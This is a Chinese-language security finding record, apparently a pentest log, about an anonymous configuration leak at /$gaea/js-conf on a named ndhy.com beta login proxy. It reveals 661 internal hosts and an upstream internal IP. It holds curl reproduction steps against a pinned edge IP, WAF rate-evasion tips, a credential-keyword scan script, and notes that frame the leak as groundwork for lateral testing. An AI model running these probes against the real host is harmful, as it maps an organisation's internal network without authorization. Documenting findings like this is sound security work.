# proxy-third-login-vlab.beta.cn.ndhy.com：仅 /$gaea/js-conf 被显式放行的环境配置泄露

## 结论

`proxy-third-login-vlab.beta.cn.ndhy.com`（预发布 beta 的第三方登录代理，Kong 3.11 EE 前置，上游实例 `10.136.9.236`）
对**完全匿名**请求的表现是「一刀切 403 + 单点例外」：

| 路径 | 结果 |
|---|---|
| `GET /` | HTTP/2 **403** / 11110B，`{"code":"WAF/ACCESS_DENIED","message":"访问受限"}` |
| `GET /zzq32142randbase1`（随机） | HTTP/2 **403** / 11110B（同构） |
| `GET /$gaea/js-conf` | HTTP/2 **200** / **123,956B**，`var gaea_js_config = {...}` |

因此这不是「全站放行」，而是**显式白名单放行了 js-conf**：`$gaea/js-conf` 恰恰是最该要求认证的那类端点，
里面是整套前端运行时配置 —— 1663 个键、661 个不同的内部主机地址。

泄露内容（示例）：

```
"uc-gateway.url":"https://uc-gateway.beta.cn.ndhy.com"
"admin-gateway.url":"https://admin-gateway.beta.cn.ndhy.com"
"edu-admin.manage.url":"https://edu-admin-manage-api.beta.cn.ndhy.com"
"manage.portal.url":"https://manage-portal-api.beta.cn.ndhy.com"
... 及 edu-admin-api / manage / proxy / processor / portal / service、x-admin、auth-third-beta 等
```

响应头 `pinpoint-traceid: proxy-third-login-vlab-10.136.9.236^...` 同时泄露上游实例内网 IP。

## 危害定级

`password` / `passwd` / `defaultPwd` / `accessKey` / `secretKey` / `appsecret` / `jdbc` / `redis`
在 body 全文（大小写不敏感）**计数均为 0**。

⇒ 拿到的是内网拓扑、管理面与认证网关坐标、框架/网关版本，**不是凭据**。
定级 **info-expose / low**，价值在于为后续横向与准入面测试提供坐标，不构成直接权限。

## 前置条件

1. 出口能直连真实边缘 `118.196.14.93:443`。
   DNS 解析出的 `43.132.195.205` / `101.37.42.196` 上没有该 vhost 的路由（打过去是 WAF 410），
   直接按 DNS 打会得出「主机不存在」的错误结论。
2. 本机若有 mitm / 企业代理，必须 `--noproxy '*'`；CONNECT 隧道下常见 502 或空包假阴性。
3. 用 `--resolve <host>:443:118.196.14.93` 钉 IP，且 SNI 保持等于 Host。
4. 无需 Cookie / Authorization / sdp-app-id。只发 GET、只读、间隔 ≥4s（前置 WAF 频率敏感）。

## 复现

```bash
H=proxy-third-login-vlab.beta.cn.ndhy.com
IP=118.196.14.93
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 阴性基线（关键）：随机路径必须被统一拦截
curl -sk --noproxy '*' -m 20 --resolve "$H:443:$IP" -H "User-Agent: $UA" \
  "https://$H/zzq32142randbase1" -D base.hdr -o base.body \
  -w '%{http_code} %{size_download}\n'
#   → 403 / 11110B
#     {"host_id":"proxy-third-login-vlab.beta.cn.ndhy.com",
#      "request_id":"proxy-third-login-vlab-10.136.9.236^1789124502302^88799",
#      "code":"WAF/ACCESS_DENIED","message":"访问受限"}

# 0b) 根路径同样 403（同构，进一步排除「路径匹配缺失」的解释）
curl -sk --noproxy '*' -m 20 --resolve "$H:443:$IP" -H "User-Agent: $UA" \
  "https://$H/" -o root.body -w '%{http_code} %{size_download}\n'

# 1) 主判据：匿名读取全量环境配置（$ 必须转义，或用单引号整段）
curl -sk --noproxy '*' -m 20 --resolve "$H:443:$IP" -H "User-Agent: $UA" \
  "https://$H/\$gaea/js-conf" -D jsconf.hdr -o jsconf.js \
  -w '%{http_code} %{size_download}\n'
#   → 200 / 123956B
#     content-type: application/javascript;charset=UTF-8
#     server: kong/3.11.0.2-enterprise-edition
#     pinpoint-traceid: proxy-third-login-vlab-10.136.9.236^1789124502302^88801
#     body: var gaea_js_config = {"elearning.data-dictionary.gateway.url.https":"https://...", ...}

# 2) 键/主机统计 + 凭据关键词体检（纯本地解析）
python3 - <<'PY'
import json,re,urllib.parse
s=open('jsconf.js',encoding='utf-8',errors='ignore').read()
d=json.loads(re.search(r'\{.*\}',s,re.S).group(0))
hosts={urllib.parse.urlparse(v).hostname for v in d.values() if isinstance(v,str) and '://' in v}
print('keys',len(d),'hosts',len(hosts))
for kw in ['password','passwd','defaultPwd','accessKey','secretKey','appsecret','jdbc','redis']:
    print(kw, len(re.findall(kw,s,re.I)))
#   → keys 1663  hosts 661   各关键词 0
PY

# 3) 交叉验证：DNS 指向的边缘上没有该 vhost（说明真实入口在 118.196.14.93）
curl -sk --noproxy '*' -m 20 --resolve "$H:443:43.132.195.205" "https://$H/" -w '\n%{http_code}\n'
```

## 判据

1. 随机路径 / 根路径返回 403 `WAF/ACCESS_DENIED`（建立「默认拒绝」基线）；
2. `/$gaea/js-conf` 返回 200，`content-type: application/javascript`，body 以 `var gaea_js_config = {` 开头；
3. JSON 解析出 ≥100 个内部主机名且含管理/认证类网关（`admin-gateway` / `uc-gateway` / `x-admin` / `auth-third`）；
4. 三条同时成立 ⇒ 判定为**显式白名单放行**的配置泄露，而不是全站可达。

## 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 410 / 无路由 / Kong 404 48B | 打到了 DNS 指向的边缘；换 `118.196.14.93` 并 `--resolve` |
| 502 / 0 字节 | 走了平台或企业 CONNECT 代理；加 `--noproxy '*'`，换可直连 VPS 出口 |
| 请求变成 `//gaea/js-conf` | shell 吃掉了 `$`；用 `\$` 或整段单引号 |
| 403 / 410 且持续 | 请求过密触发 WAF；降到 ≥4s、只发 GET |
| 拿到 200 但不能证明是漏洞 | 没做随机路径阴性对照；补做步骤 0 |

## 危害边界（已核实）

- **已达成**：内网拓扑、661 个内部主机、管理与认证网关坐标、上游实例 IP `10.136.9.236`、Kong 版本 —— info-expose / low。
- **未达成**：未取得令牌、未登录后台、未命令执行、未读写数据库；配置内凭据关键词全 0。
- **证伪条件**：该路径返回 401/403；或 body 不含 `gaea_js_config`；或随机路径同样 200（则为全站放行，另立结论）。

## 与其它条目的关系

- id=721（`101com-beta-third-auth-proxy-family-anon-stacktrace-jsconf-e`）记录的是同一批
  `*.beta.cn.ndhy.com` 主机族在 118.196.14.93 上的「栈泄露 + js-conf」问题，涉及 binhai-integration /
  cljxx-authentication 等**另一批主机**（上游 IP 为 10.136.2.75 / 10.136.18.214 等）。
  本条是其**新增的独立实例**：新主机、上游 10.136.9.236、且行为不同 —— 该主机根路径与随机路径
  是 WAF 403（不是回吐 Spring 栈），只有 js-conf 被显式放行。复测时两条互为补充：
  先按 721 找边缘，再按本条做「403 vs 200」成对对照。
